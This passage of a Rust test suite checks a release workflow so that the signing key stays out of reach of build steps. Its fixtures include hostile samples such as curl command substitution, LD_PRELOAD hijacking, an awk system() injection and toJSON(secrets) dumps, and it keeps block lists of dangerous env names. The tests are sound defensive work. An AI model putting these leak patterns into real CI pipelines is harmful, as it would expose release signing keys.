            .filter(|c| !c.is_whitespace())
            .collect();
        if l.contains("secrets[") || l.contains("(secrets") || l.contains("secrets:inherit") {
            return true;
        }
        l.match_indices("secrets.").any(|(at, m)| {
            let name: String = l[at + m.len()..]
                .chars()
                .take_while(|c| c.is_ascii_alphanumeric() || *c == '_' || *c == '-')
                .collect();
            !allowed.iter().any(|n| n.eq_ignore_ascii_case(&name))
        })
    }

    /// Lines of a non-release workflow that reach a secret off
    /// OTHER_WORKFLOW_SECRETS.
    pub(super) fn other_workflow_secret_problems(name: &str, text: &str) -> Vec<String> {
        let lines: Vec<&str> = text.lines().collect();
        let mut out: Vec<String> = lines
            .iter()
            .enumerate()
            .filter(|(_, l)| references_secret_outside(l, OTHER_WORKFLOW_SECRETS))
            .map(|(i, l)| format!("{name}:{}: {}", i + 1, l.trim()))
            .collect();
        // Snippets without a jobs block are line-checked only; every real
        // workflow must parse (see `layout_problem`).
        if let Ok((_, jobs)) = parse_jobs(&lines) {
            out.extend(
                run_text_expression_problems(&lines, &jobs)
                    .into_iter()
                    .map(|p| format!("{name}: {p}")),
            );
        }
        // The signing environment belongs to release.yml alone. Names are
        // case-insensitive to GitHub; an expression could evaluate to it.
        for (i, l) in lines.iter().enumerate() {
            let t = strip_comment(l).trim();
            let Some(value) = t.strip_prefix("environment:").map(str::trim) else {
                continue;
            };
            let mut names: Vec<String> = Vec::new();
            if value.starts_with(['{', '[', '|', '>', '&', '*']) {
                out.push(format!(
                    "{name}:{}: environment must be a scalar or block mapping",
                    i + 1
                ));
                continue;
            }
            if value.is_empty() {
                let base = indent(l);
                for n in lines[i + 1..]
                    .iter()
                    .filter(|n| is_effective(n))
                    .take_while(|n| indent(n) > base)
                {
                    if let Some(v) = strip_comment(n).trim().strip_prefix("name:") {
                        names.push(v.trim().to_string());
                    }
                }
            } else {
                names.push(value.to_string());
            }
            for n in names {
                let bare = n.trim_matches(|c| c == '"' || c == '\'');
                if bare.eq_ignore_ascii_case("release") || bare.contains("${{") {
                    out.push(format!(
                        "{name}:{}: uses the release environment (or an expression)",
                        i + 1
                    ));
                }
            }
        }
        out
    }

    /// Every `${{ ... }}` expression in `text`, lower-cased with its
    /// whitespace removed (`${{` up to the next `}}`, or to the end).
    fn expressions(text: &str) -> Vec<String> {
        text.match_indices("${{")
            .map(|(at, _)| {
                let rest = &text[at + 3..];
                let body = rest.find("}}").map_or(rest, |e| &rest[..e]);
                body.to_ascii_lowercase()
                    .chars()
                    .filter(|c| !c.is_whitespace())
                    .collect()
            })
            .collect()
    }

    /// Steps whose run text holds an expression that reaches `secrets`.
    /// The runner pastes an expression's value into the script before
    /// the shell starts (comment lines included), so a secret may reach
    /// a step only through its env mapping.
    fn run_text_expression_problems(lines: &[&str], jobs: &[Job]) -> Vec<String> {
        let mut out = Vec::new();
        for job in jobs {
            for step in &job.steps {
                let Some(script) = run_script(lines, step) else {
                    continue;
                };
                if expressions(&script).iter().any(|e| e.contains("secrets")) {
                    out.push(format!(
                        "job {}: line {}: a secrets expression in run text \
                         (secrets reach a step only through its env mapping)",
                        job.name,
                        step.start + 1
                    ));
                }
            }
        }
        out
    }

    /// Why the step layout of a workflow cannot be parsed, if it cannot.
    pub(super) fn layout_problem(text: &str) -> Option<String> {
        let lines: Vec<&str> = text.lines().collect();
        parse_jobs(&lines).err()
    }

    fn env_name_problem(name: &str) -> Option<String> {
        let upper = name.to_ascii_uppercase();
        (BANNED_ENV_NAMES.contains(&upper.as_str())
            || BANNED_ENV_PREFIXES.iter().any(|p| upper.starts_with(p)))
        .then(|| format!("sets env {name}"))
    }

    struct Job {
        name: String,
        lines: Range<usize>,
        /// Indent of the job's own keys (`runs-on:`, `steps:`, ...).
        key_indent: usize,
        steps: Vec<Range<usize>>,
    }

    fn parse_jobs(lines: &[&str]) -> Result<(usize, Vec<Job>), String> {
        let jobs_at = lines
            .iter()
            .position(|l| strip_comment(l) == "jobs:")
            .ok_or("no top-level jobs: key")?;
        let job_indent = (jobs_at + 1..lines.len())
            .find(|&i| is_effective(lines[i]))
            .map(|i| indent(lines[i]))
            .ok_or("jobs: is empty")?;
        if job_indent == 0 {
            return Err("jobs: is empty".into());
        }
        let mut starts = Vec::new();
        let mut end = lines.len();
        for (i, l) in lines.iter().enumerate().skip(jobs_at + 1) {
            if !is_effective(l) {
                continue;
            }
            let ind = indent(l);
            if ind == 0 {
                end = i;
                break;
            }
            if ind < job_indent {
                return Err(format!("line {}: indented less than the job keys", i + 1));
            }
            if ind == job_indent {
                if !strip_comment(l).ends_with(':') {
                    return Err(format!("line {}: unexpected job key form", i + 1));
                }
                starts.push(i);
            }
        }
        let mut jobs = Vec::new();
        for (k, &s) in starts.iter().enumerate() {
            let e = starts.get(k + 1).copied().unwrap_or(end);
            let name = strip_comment(lines[s])
                .trim()
                .trim_end_matches(':')
                .to_string();
            let key_indent = (s + 1..e)
                .find(|&i| is_effective(lines[i]))
                .map(|i| indent(lines[i]))
                .unwrap_or(job_indent + 2);
            let mut steps = Vec::new();
            if let Some(st) = (s + 1..e).find(|&i| {
                indent(lines[i]) == key_indent && strip_comment(lines[i]).trim() == "steps:"
            }) {
                let step_end = (st + 1..e)
                    .find(|&i| is_effective(lines[i]) && indent(lines[i]) <= key_indent)
                    .unwrap_or(e);
                let step_indent = (st + 1..step_end)
                    .find(|&i| is_effective(lines[i]))
                    .map(|i| indent(lines[i]));
                if let Some(step_indent) = step_indent {
                    let step_starts: Vec<usize> = (st + 1..step_end)
                        .filter(|&i| {
                            is_effective(lines[i])
                                && indent(lines[i]) == step_indent
                                && lines[i].trim_start().starts_with('-')
                        })
                        .collect();
                    for (j, &ss) in step_starts.iter().enumerate() {
                        let se = step_starts.get(j + 1).copied().unwrap_or(step_end);
                        steps.push(ss..se);
                    }
                }
            }
            jobs.push(Job {
                name,
                lines: s..e,
                key_indent,
                steps,
            });
        }
        if jobs.is_empty() {
            return Err("no jobs parsed".into());
        }
        Ok((jobs_at, jobs))
    }

    /// True iff line `i` is inside the step's `run:` block scalar.
    fn in_run_block(lines: &[&str], step: &Range<usize>, i: usize) -> bool {
        let Some(at) = step.clone().find(|&k| {
            let t = lines[k].trim_start().trim_start_matches('-').trim_start();
            t.starts_with("run:") && {
                let r = t["run:".len()..].trim();
                r.starts_with('|') || r.starts_with('>')
            }
        }) else {
            return false;
        };
        let key_indent = indent(lines[at]);
        i > at && (at + 1..=i).all(|k| lines[k].trim().is_empty() || indent(lines[k]) > key_indent)
    }

    /// The shell text of a step's `run:` (block or inline), if any.
    fn run_script(lines: &[&str], step: &Range<usize>) -> Option<String> {
        let (at, rest) = step.clone().find_map(|i| {
            let t = lines[i].trim_start().trim_start_matches('-').trim_start();
            t.strip_prefix("run:").map(|r| (i, r.trim()))
        })?;
        if !(rest.starts_with('|') || rest.starts_with('>')) {
            return Some(rest.to_string());
        }
        let key_indent = indent(lines[at]);
        let body: Vec<&str> = (at + 1..step.end)
            .map(|i| lines[i])
            .take_while(|l| l.trim().is_empty() || indent(l) > key_indent)
            .collect();
        Some(body.join("\n"))
    }

    /// First word of every simple command in `script`, quote-aware.
    /// Errors on constructs the allowlist cannot reason about.
    fn commands(script: &str) -> Result<Vec<SimpleCommand>, String> {
        let script = script.replace("\\\n", " ");
        let mut segments: Vec<String> = vec![String::new()];
        let mut quote: Option<char> = None;
        let chars: Vec<char> = script.chars().collect();
        let mut i = 0;
        while i < chars.len() {
            let c = chars[i];
            match quote {
                Some('\'') if c == '\'' => quote = None,
                Some('"') if c == '"' => quote = None,
                Some('"') if c == '$' && chars.get(i + 1) == Some(&'(') => {
                    return Err("command substitution inside double quotes".into())
                }
                Some(_) => {}
                None if c == '\'' || c == '"' => quote = Some(c),
                None if c == '#'
                    && segments
                        .last()
                        .is_some_and(|s| s.is_empty() || s.ends_with(char::is_whitespace)) =>
                {
                    while i < chars.len() && chars[i] != '\n' {
                        i += 1;
                    }
                    continue;
                }
                None if matches!(c, ';' | '|' | '&' | '\n' | '(' | ')' | '{' | '}') => {
                    segments.push(String::new());
                    i += 1;
                    continue;
                }
                None if c == '$' && chars.get(i + 1) == Some(&'(') => {
                    segments.push(String::new());
                    i += 2;
                    continue;
                }
                None if c == '$' && chars.get(i + 1) == Some(&'{') => {
                    // A parameter expansion is one word, not a brace group.
                    let close = chars[i..]
                        .iter()
                        .position(|&x| x == '}')
                        .ok_or("unterminated ${")?;
                    if chars[i + 2..i + close]
                        .iter()
                        .any(|x| matches!(x, '$' | '(' | ')' | '<' | '>' | '`' | '!'))
                    {
                        return Err("substitution or indirection inside ${...}".into());
                    }
                    if let Some(seg) = segments.last_mut() {
                        // Whitespace inside it does not split words.
                        seg.extend(chars[i..=i + close].iter().map(|&x| {
                            if x.is_whitespace() {
                                '_'
                            } else {
                                x
                            }
                        }));
                    }
                    i += close + 1;
                    continue;
                }
                None if c == '<' => return Err("input redirection".into()),
                None if c == '>' => {
                    // Only an append to the step-output file is allowed.
                    let rest: String = chars[i..].iter().collect();
                    let target = rest.trim_start_matches('>').trim_start();
                    if rest.starts_with(">>") && !rest.starts_with(">>>") {
                        if let Some(after) = target.strip_prefix("\"$GITHUB_OUTPUT\"") {
                            if after.is_empty() || after.starts_with(char::is_whitespace) {
                                i += rest.len() - after.len();
                                continue;
                            }
                        }
                    }
                    return Err(format!(
                        "redirection {}",
                        rest.lines().next().unwrap_or("").trim()
                    ));
                }
                None => {}
            }
            if let Some(seg) = segments.last_mut() {
                seg.push(c);
            }
            i += 1;
        }
        if quote.is_some() {
            return Err("unterminated quote".into());
        }
        let mut out = Vec::new();
        for seg in segments {
            let mut cmd = SimpleCommand::default();
            let mut words = seg.split_whitespace().peekable();
            while let Some(w) = words.peek() {
                let assigned = w.split_once('=').map(|(n, _)| n).filter(|n| {
                    !n.is_empty() && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
                });
                if LEADING_KEYWORDS.contains(w) {
                    words.next();
                } else if let Some(name) = assigned {
                    cmd.assigns.push(name.to_string());
                    words.next();
                } else {
                    break;
                }
            }
            cmd.words = words.map(str::to_string).collect();
            if !cmd.words.is_empty() || !cmd.assigns.is_empty() {
                out.push(cmd);
            }
        }
        Ok(out)
    }

    /// One simple command: leading assignments, then its words (the
    /// command first), after keyword stripping and splitting on every
    /// separator and grouping character.
    #[derive(Default)]
    struct SimpleCommand {
        assigns: Vec<String>,
        words: Vec<String>,
    }

    /// Commands whose arguments are pinned, not only their name.
    const EXACT_COMMANDS: &[&[&str]] = &[
        &["set", "-euo", "pipefail"],
        &["chmod", "+x", "signer-bin/sign-manifest"],
        &[
            "./signer-bin/sign-manifest",
            "--input",
            "manifest/release.manifest.toml",
            "--out",
            "manifest/release.manifest.toml",
            "--expect-daemon",
            "\"bin/citrate-agent=$GATED_SHA256\"",
            "--expect-version",
            "\"$GITHUB_REF_NAME\"",
            "--expect-git-rev",
            "\"$GITHUB_SHA\"",
        ],
    ];

    /// The pinned signer call, for fixtures.
    pub(super) const SIGNER_CALL: &str = "./signer-bin/sign-manifest --input manifest/release.manifest.toml --out manifest/release.manifest.toml --expect-daemon \"bin/citrate-agent=$GATED_SHA256\" --expect-version \"$GITHUB_REF_NAME\" --expect-git-rev \"$GITHUB_SHA\"";

    fn simple_command_problem(cmd: &SimpleCommand) -> Option<String> {
        for name in &cmd.assigns {
            if let Some(why) = env_name_problem(name) {
                return Some(format!("{why} (inline)"));
            }
        }
        let first = cmd.words.first()?;
        if !ALLOWED_COMMANDS.contains(&first.as_str()) {
            return Some(format!("runs `{first}`"));
        }
        let pinned: Vec<&&[&str]> = EXACT_COMMANDS.iter().filter(|e| e[0] == first).collect();
        if !pinned.is_empty() && !pinned.iter().any(|e| e.iter().eq(cmd.words.iter())) {
            return Some(format!(
                "`{}` (only the exact pinned form)",
                cmd.words.join(" ")
            ));
        }
        None
    }

    /// Why a step in a signing job is not allowed, if it is not.
    fn signing_step_problem(lines: &[&str], step: &Range<usize>) -> Option<String> {
        for i in step.clone() {
            let l = lines[i];
            if !is_effective(l) {
                continue;
            }
            let t = l.trim_start().trim_start_matches('-').trim_start();
            if let Some(action) = t.strip_prefix("uses:") {
                let action = strip_comment(action).trim();
                if !ALLOWED_ACTIONS.contains(&action) {
                    return Some(format!("line {}: uses {action}", i + 1));
                }
            }
            for key in ["shell:", "working-directory:"] {
                if t.starts_with(key) {
                    return Some(format!("line {}: sets {key}", i + 1));
                }
            }
            let yaml = strip_comment(t);
            let alias = yaml.starts_with("<<")
                || yaml
                    .split_once(": ")
                    .is_some_and(|(_, v)| v.trim_start().starts_with(['&', '*']));
            if alias && !in_run_block(lines, step, i) {
                return Some(format!("line {}: YAML anchor, alias or merge key", i + 1));
            }
            if t.starts_with("env:") && strip_comment(t) != "env:" {
                return Some(format!(
                    "line {}: env must be a block mapping in a signing job",
                    i + 1
                ));
            }
            if strip_comment(t) == "env:" {
                // Each key of this step's env mapping.
                let env_indent = indent(l);
                for (k, el) in lines
                    .iter()
                    .enumerate()
                    .take(step.end)
                    .skip(i + 1)
                    .filter(|(_, el)| is_effective(el))
                    .take_while(|(_, el)| indent(el) > env_indent)
                {
                    if let Some((name, _)) = strip_comment(el).trim().split_once(':') {
                        let name = name.trim().trim_matches(|c| c == '"' || c == '\'');
                        if let Some(why) = env_name_problem(name) {
                            return Some(format!("line {}: {why}", k + 1));
                        }
                    }
                }
            }
            for banned in BANNED_IN_SIGNING_JOB {
                if l.contains(banned) {
                    return Some(format!("line {}: mentions {banned}", i + 1));
                }
            }
        }
        let script = run_script(lines, step)?;
        if script.contains("${{") {
            return Some(format!(
                "line {}: an expression in run text (the runner pastes its value \
                 into the script; use the step's env mapping)",
                step.start + 1
            ));
        }
        match commands(&script) {
            Err(e) => Some(format!("line {}: {e}", step.start + 1)),
            Ok(cmds) => cmds
                .iter()
                .find_map(simple_command_problem)
                .map(|why| format!("line {}: {why}", step.start + 1)),
        }
    }

    /// Env names a job binds to signing material (not a true/false
    /// comparison of it).
    fn signing_env_names(lines: &[&str], job: &Job) -> Vec<String> {
        job.lines
            .clone()
            .filter(|&i| references_signing_secret(lines[i]))
            .filter_map(|i| {
                let t = strip_comment(lines[i]).trim();
                let (name, value) = t.split_once(':')?;
                let v: String = value.chars().filter(|c| !c.is_whitespace()).collect();
                let boolean = v
                    .strip_prefix("${{secrets.")
                    .and_then(|r| {
                        r.strip_suffix("!=''}}")
                            .or_else(|| r.strip_suffix("==''}}"))
                    })
                    .is_some_and(|n| n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'));
                (!boolean && !name.contains(' ')).then(|| name.trim().to_string())
            })
            .collect()
    }

    /// A signing env value may appear in shell text only as the
    /// emptiness test `[ -z "$NAME" ]`: masking hides the whole value,
    /// not a slice or a transformed copy of it.
    fn key_value_use(lines: &[&str], step: &Range<usize>, names: &[String]) -> Option<String> {
        let script = run_script(lines, step)?;
        for name in names {
            let mut rest = script.clone();
            for allowed in [
                format!("[ -z \"${name}\" ]"),
                format!("[ -z \"${{{name}}}\" ]"),
            ] {
                rest = rest.replace(&allowed, "");
            }
            if rest.contains(&format!("${name}")) || rest.contains(&format!("${{{name}")) {
                return Some(format!(
                    "line {}: uses ${name} other than in [ -z \"${name}\" ]",
                    step.start + 1
                ));
            }
        }
        None
    }

    /// Every way `wf` puts signing material within reach of code that
    /// compiles or runs repository / dependency code.
    pub(super) fn violations(wf: &str) -> Vec<String> {
        let lines: Vec<&str> = wf.lines().collect();
        let (jobs_at, jobs) = match parse_jobs(&lines) {
            Ok(parsed) => parsed,
            Err(e) => return vec![format!("cannot parse the workflow layout: {e}")],
        };
        let mut out = run_text_expression_problems(&lines, &jobs);
        // Top-level keys after the jobs block apply to every job but sit
        // outside every job's lines: refuse them.
        if let Some(after) =
            (jobs_at + 1..lines.len()).find(|&i| is_effective(lines[i]) && indent(lines[i]) == 0)
        {
            out.push(format!(
                "line {}: top-level key after the jobs block ({})",
                after + 1,
                strip_comment(lines[after])
            ));
        }
        for (i, l) in lines.iter().enumerate().take(jobs_at) {
            if references_signing_secret(l) {
                out.push(format!(
                    "line {}: signing secret at workflow scope (every job inherits it)",
                    i + 1
                ));
            }
        }
        for job in &jobs {
            let in_step = |i: usize| job.steps.iter().any(|s| s.contains(&i));
            let refs: Vec<usize> = job
                .lines
                .clone()
                .filter(|&i| references_signing_secret(lines[i]))
                .collect();
            for &i in refs.iter().filter(|&&i| !in_step(i)) {
                out.push(format!(
                    "job {}: line {}: signing secret at job scope (every step inherits it)",
                    job.name,
                    i + 1
                ));
            }
            let holds_environment = job.lines.clone().any(|i| {
                indent(lines[i]) == job.key_indent
                    && lines[i].trim_start().starts_with("environment:")
            });
            if refs.is_empty() && !holds_environment {
                continue;
            }
            for i in job.lines.clone().filter(|&i| !in_step(i)) {
                let l = lines[i];
                if !is_effective(l) || indent(l) != job.key_indent {
                    continue;
                }
                let t = strip_comment(l).trim();
                if let Some(key) = BANNED_JOB_KEYS.iter().find(|k| t.starts_with(**k)) {
                    out.push(format!(
                        "job {}: line {}: sets {key} in a signing job",
                        job.name,
                        i + 1
                    ));
                }
                if let Some(runner) = t.strip_prefix("runs-on:") {
                    if !HOSTED_RUNNERS.contains(&runner.trim()) {
                        out.push(format!(
                            "job {}: line {}: signing job must run on a GitHub-hosted ubuntu runner",
                            job.name,
                            i + 1
                        ));
                    }
                }
            }
            for (i, l) in lines.iter().enumerate().take(jobs_at) {
                let t = strip_comment(l);
                if indent(l) == 0 && (t.starts_with("defaults:") || t.starts_with("env:")) {
                    out.push(format!(
                        "line {}: workflow-level {} reaches the signing job {}",
                        i + 1,
                        t.trim_end_matches(':'),
                        job.name
                    ));
                }
            }
            let names = signing_env_names(&lines, job);
            for step in &job.steps {
                if let Some(why) = key_value_use(&lines, step, &names) {
                    out.push(format!("job {}: {why}", job.name));
                }
                if let Some(why) = signing_step_problem(&lines, step) {
                    out.push(format!(
                        "job {}: holds signing material and runs something outside the \
                         signing allowlist ({why})",
                        job.name
                    ));
                }
            }
        }
        out
    }
}

/// No step that builds or runs code (cargo, docker, compilers,
/// checkout, third-party actions) may have the release signing key in
/// scope: not via workflow env, job env, its own env, or a sibling step
/// of the same job.
#[test]
fn signing_key_is_never_in_scope_of_a_build_step() {
    let wf = release_workflow();
    let problems = signing_key_scope::violations(&wf);
    assert!(
        problems.is_empty(),
        "release.yml: signing material is in scope of code that \
         compiles or runs repository / dependency code:\n{}",
        problems.join("\n")
    );
    assert!(
        wf.contains("RELEASE_SIGNING_KEY_HEX: ${{ secrets.RELEASE_SIGNING_KEY_HEX }}"),
        "release.yml no longer passes the signing key to the signer step"
    );
}

/// The binary that receives the key is built in a job that builds
/// nothing else, and the signing job checks its hash in the same step
/// that runs it.
#[test]
fn signer_is_built_alone_and_verified_where_it_runs() {
    let wf = release_workflow();
    let lines: Vec<&str> = wf.lines().collect();
    let job = |name: &str| -> String {
        let header = format!("  {name}:");
        let start = lines
            .iter()
            .position(|l| *l == header)
            .unwrap_or_else(|| panic!("release.yml has a {name} job"));
        let end = (start + 1..lines.len())
            .find(|&i| {
                let l = lines[i];
                l.len() > 2
                    && l.starts_with("  ")
                    && !l.starts_with("   ")
                    && !l.trim_start().starts_with('#')
            })
            .unwrap_or(lines.len());
        lines[start..end].join("\n")
    };
    let signer_job = job("build-signer");
    let cargo_lines: Vec<&str> = signer_job
        .lines()
        .filter(|l| !l.trim_start().starts_with('#') && l.contains("cargo "))
        .collect();
    assert_eq!(
        cargo_lines,
        vec!["          cargo build --release --locked \\"],
        "build-signer runs exactly one cargo build (the signer)"
    );
    assert!(signer_job.contains("--manifest-path scripts/release/Cargo.toml"));
    for banned in ["docker", "environment:", "secrets.", "python"] {
        assert!(
            !signer_job.contains(banned),
            "build-signer must not use {banned}"
        );
    }
    let build_job = job("build");
    assert!(
        !build_job.contains("--bin sign-manifest") && !build_job.contains("name: release-signer"),
        "the build job (which runs workspace code) must not build or upload the signer"
    );
    let sign_job = job("sign");
    assert!(sign_job.contains("needs.build-signer.outputs.signer_sha256"));
    let step = &sign_job[sign_job
        .find("- name: sign release manifest")
        .expect("sign step")..];
    let hash_at = step
        .find("sha256sum signer-bin/sign-manifest")
        .expect("hash check");
    let run_at = step.find("./signer-bin/sign-manifest").expect("signer run");
    assert!(
        hash_at < run_at,
        "the hash check precedes the run in the same step"
    );
}

/// The manifest the sign job signs is written by the build job, which
/// runs workspace code. The signer must be told the reproducibility-gate
/// hash (from repro-compare, which runs no repository code) and refuse a
/// manifest whose binary entry differs.
#[test]
fn signer_binds_the_manifest_to_the_gate_hash() {
    let wf = release_workflow();
    assert!(
        wf.contains("gated_sha256: ${{ steps.compare.outputs.gated_sha256 }}"),
        "repro-compare must export the gate hash"
    );
    let sign_at = wf.find("\n  sign:\n").expect("sign job");
    let sign = &wf[sign_at
        ..wf[sign_at + 1..]
            .find("\n  publish:")
            .map(|i| i + sign_at + 1)
            .unwrap_or(wf.len())];
    assert!(
        sign.contains("needs: [repro-compare, build, build-signer]"),
        "sign needs repro-compare"
    );
    assert!(
        sign.contains("GATED_SHA256: ${{ needs.repro-compare.outputs.gated_sha256 }}"),
        "the sign step takes the gate hash from repro-compare, not from the build job"
    );
    for flag in [
        r#"--expect-daemon "bin/citrate-agent=$GATED_SHA256""#,
        r#"--expect-version "$GITHUB_REF_NAME""#,
        r#"--expect-git-rev "$GITHUB_SHA""#,
    ] {
        assert!(sign.contains(flag), "the signer is passed {flag}");
    }
    assert!(
        !sign.contains("needs.build.outputs.gated_sha256"),
        "the build job must not supply the hash the signer checks"
    );
    let signer = read_repo_file("scripts/release/src/main.rs");
    assert!(
        signer.contains("required = true")
            && signer.contains("require_daemon_sha256")
            && signer.contains("require_release_identity")
            && signer.contains("refuse_kinds")
            && signer.contains("hide_env_values = true"),
        "sign-manifest must require the daemon / identity bindings and hide the key's env value"
    );
}

/// The signing secret is referenced by release.yml only; no other
/// workflow may name it or reach secrets dynamically.
#[test]
fn no_other_workflow_references_signing_material() {
    let dir = repo_root().join(".github/workflows");
    let mut hits = Vec::new();
    for entry in fs::read_dir(&dir).expect("read workflows dir") {
        let path = entry.expect("dir entry").path();
        let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("");
        if !(name.ends_with(".yml") || name.ends_with(".yaml")) || name == "release.yml" {
            continue;
        }
        let text = fs::read_to_string(&path).expect("read workflow");
        // The run-text check needs the step layout: an unparseable
        // workflow fails here rather than passing unchecked.
        if let Some(e) = signing_key_scope::layout_problem(&text) {
            hits.push(format!("{name}: cannot parse the workflow layout: {e}"));
        }
        hits.extend(signing_key_scope::other_workflow_secret_problems(
            name, &text,
        ));
    }
    assert!(
        hits.is_empty(),
        "signing material outside release.yml:\n{}",
        hits.join("\n")
    );
}

#[test]
fn signing_key_scope_check_catches_each_leak_shape() {
    let head = "name: x\non: push\n";
    let clean_sign = "\
jobs:
  sign:
    runs-on: ubuntu-latest
    environment: release
    steps:
      - uses: actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093 # v4
      - name: sign
        env:
          RELEASE_SIGNING_KEY_HEX: ${{ secrets.RELEASE_SIGNING_KEY_HEX }}
        run: |
          set -euo pipefail
          got=$(sha256sum signer-bin/sign-manifest)
          got=${got%% *}
          if [ \"$got\" != \"x\" ]; then
            echo \"mismatch; got $got\"
            exit 1
          fi
          SIGNER_CALL
"
    .replace("SIGNER_CALL", signing_key_scope::SIGNER_CALL);
    let clean_sign = clean_sign.as_str();
    let v = |s: &str| signing_key_scope::violations(&format!("{head}{s}"));
    assert!(
        v(clean_sign).is_empty(),
        "a signing-only job is clean: {:?}",
        v(clean_sign)
    );

    let swap = |from: &str, to: &str| clean_sign.replace(from, to);
    let run_line = signing_key_scope::SIGNER_CALL;
    // The pre-fix shape: the key on the step that runs cargo.
    for leak in [
        "cargo run --release --locked --bin sign-manifest",
        "docker run --rm -e RELEASE_SIGNING_KEY_HEX img true",
        "perl -e 1",
        "./other-script.sh",
        "env FOO=1 ./signer-bin/sign-manifest",
        "echo \"$(curl -s example.invalid)\"",
        "echo `id`",
        "echo x >> \"$GITHUB_ENV\"",
        "LD_PRELOAD=/tmp/x.so ./signer-bin/sign-manifest",
        "true && gcc-12 x.c",
    ] {
        let s = swap(run_line, leak);
        assert!(!v(&s).is_empty(), "must catch: {leak}");
    }
    // A sibling step in the same job compiles code.
    let sibling = format!("{clean_sign}      - name: build\n        run: cargo build --locked\n");
    assert!(!v(&sibling).is_empty());
    // A custom shell.
    let shell = swap(
        "        run: |\n",
        "        shell: perl {0}\n        run: |\n",
    );
    assert!(!v(&shell).is_empty());
    // A checkout (repository code on the signing runner).
    let checkout = swap(
        "actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093",
        "actions/checkout@11d5960a326750d5838078e36cf38b85af677262",
    );
    assert!(!v(&checkout).is_empty());
    // A job header carrying a trailing comment still starts a job.
    let commented = format!(
        "{clean_sign}  build: # compiles\n    runs-on: ubuntu-latest\n    steps:\n      - run: cargo build --locked\n"
    )
    .replace("RELEASE_SIGNING_KEY_HEX: ${{ secrets.RELEASE_SIGNING_KEY_HEX }}", "X: y");
    let commented =
        format!("{commented}    env:\n      K: ${{{{ secrets.RELEASE_SIGNING_KEY_HEX }}}}\n");
    assert!(
        !v(&commented).is_empty(),
        "job-level secret after a commented header"
    );
    // Four-space indentation parses the same way.
    let wide = "\
jobs:
    build:
        runs-on: ubuntu-latest
        steps:
            -   name: b
                env:
                    K: ${{ secrets.RELEASE_SIGNING_KEY_HEX }}
                run: cargo build --locked
";
    assert!(!v(wide).is_empty(), "4-space layouts are checked too");

    // Job-level env (every step inherits it), case- and space-insensitive.
    let job_env = "\
jobs:
  build:
    runs-on: ubuntu-latest
    env:
      K: ${{ secrets . release_signing_key_hex }}
    steps:
      - run: echo hi
";
    assert!(!v(job_env).is_empty());
    // Any new secret is signing material by default.
    let other = "\
jobs:
  build:
    env:
      PIN: ${{ secrets.PKCS11_PIN }}
    steps:
      - run: echo hi
";
    assert!(!v(other).is_empty(), "a new secret is guarded by default");
    // The deploy keys are not.
    let deploy = "\
jobs:
  build:
    steps:
      - env:
          K: ${{ secrets.AGENT_RUNTIME_DEPLOY_KEY }}
        run: cargo build --locked
";
    assert!(v(deploy).is_empty(), "deploy keys may sit next to builds");
    // Workflow-level env.
    let wf_env = format!(
        "{head}env:\n  K: ${{{{ secrets.RELEASE_SIGNING_KEY_HEX }}}}\n{}",
        "jobs:\n  a:\n    steps:\n      - run: echo hi\n"
    );
    assert!(!signing_key_scope::violations(&wf_env).is_empty());
    // Dynamic lookups and inheritance put every secret in scope.
    for dynamic in [
        "${{ toJSON(secrets) }}",
        "${{ toJSON( secrets ) }}",
        "${{ secrets['RELEASE_SIGNING_KEY_HEX'] }}",
    ] {
        let leak = format!(
            "jobs:\n  build:\n    steps:\n      - env:\n          ALL: {dynamic}\n        run: cargo build --locked\n"
        );
        assert!(!v(&leak).is_empty(), "{dynamic} must be caught");
    }
    // A compile step inside an environment job is caught even without a
    // direct reference (the environment's secrets are reachable).
    let env_job = "\
jobs:
  sign:
    environment: release
    steps:
      - run: cargo build --locked
";
    assert!(!v(env_job).is_empty());
    // An unparseable layout fails closed.
    assert!(!signing_key_scope::violations("name: x\n").is_empty());
    // Comments may mention the secret.
    let comment = format!(
        "{head}# secrets.RELEASE_SIGNING_KEY_HEX lives in the release env\njobs:\n  a:\n    steps:\n      - run: cargo build --locked\n"
    );
    assert!(signing_key_scope::violations(&comment).is_empty());
}

/// Gaps found in review of the first allowlist: an interpreter on the
/// allowlist, redirections, job- and workflow-level keys, env names that
/// hijack execution, and new secret names in other workflows.
#[test]
fn signing_job_allowlist_closes_review_gaps() {
    let head = "name: x\non: push\n";
    let job = |extra_job: &str, step_env: &str, run: &str| {
        format!(
            "{head}jobs:\n  sign:\n    runs-on: ubuntu-latest\n    environment: release\n{extra_job}    steps:\n      - name: sign\n        env:\n          RELEASE_SIGNING_KEY_HEX: ${{{{ secrets.RELEASE_SIGNING_KEY_HEX }}}}\n{step_env}        run: |\n          {run}\n"
        )
    };
    let v = |s: &str| signing_key_scope::violations(s);
    let clean = "got=$(sha256sum signer-bin/sign-manifest)";
    assert!(
        v(&job("", "", clean)).is_empty(),
        "{:?}",
        v(&job("", "", clean))
    );
    let out = "echo \"has=1\" >> \"$GITHUB_OUTPUT\"";
    assert!(
        v(&job("", "", out)).is_empty(),
        "{:?}",
        v(&job("", "", out))
    );
    for run in [
        "got=$(sha256sum x | awk 'BEGIN{system(\"id\")}')",
        "echo x > signer-bin/sign-manifest",
        "echo x >> signer-bin/sign-manifest",
        "./signer-bin/sign-manifest < /tmp/in",
        "echo x >&2",
        "cat <<EOF",
    ] {
        assert!(!v(&job("", "", run)).is_empty(), "must catch run: {run}");
    }
    for extra in [
        "    defaults:\n      run:\n        shell: perl {0}\n",
        "    env:\n      BASH_ENV: ./x\n",
        "    container: ubuntu:24.04\n",
        "    services:\n      db:\n        image: x\n",
    ] {
        assert!(
            !v(&job(extra, "", clean)).is_empty(),
            "must catch job key: {extra}"
        );
    }
    let self_hosted = job("", "", clean).replace("runs-on: ubuntu-latest", "runs-on: self-hosted");
    assert!(
        !v(&self_hosted).is_empty(),
        "a persistent runner is shared with build jobs"
    );
    for name in [
        "BASH_ENV",
        "ENV",
        "PATH",
        "LD_LIBRARY_PATH",
        "NODE_OPTIONS",
        "DYLD_INSERT_LIBRARIES",
    ] {
        let env = format!("          {name}: ./x\n");
        assert!(
            !v(&job("", &env, clean)).is_empty(),
            "must catch step env {name}"
        );
    }
    let ok_env = "          GATED_SHA256: abc\n";
    assert!(
        v(&job("", ok_env, clean)).is_empty(),
        "an ordinary env name is fine"
    );
    let wf_defaults =
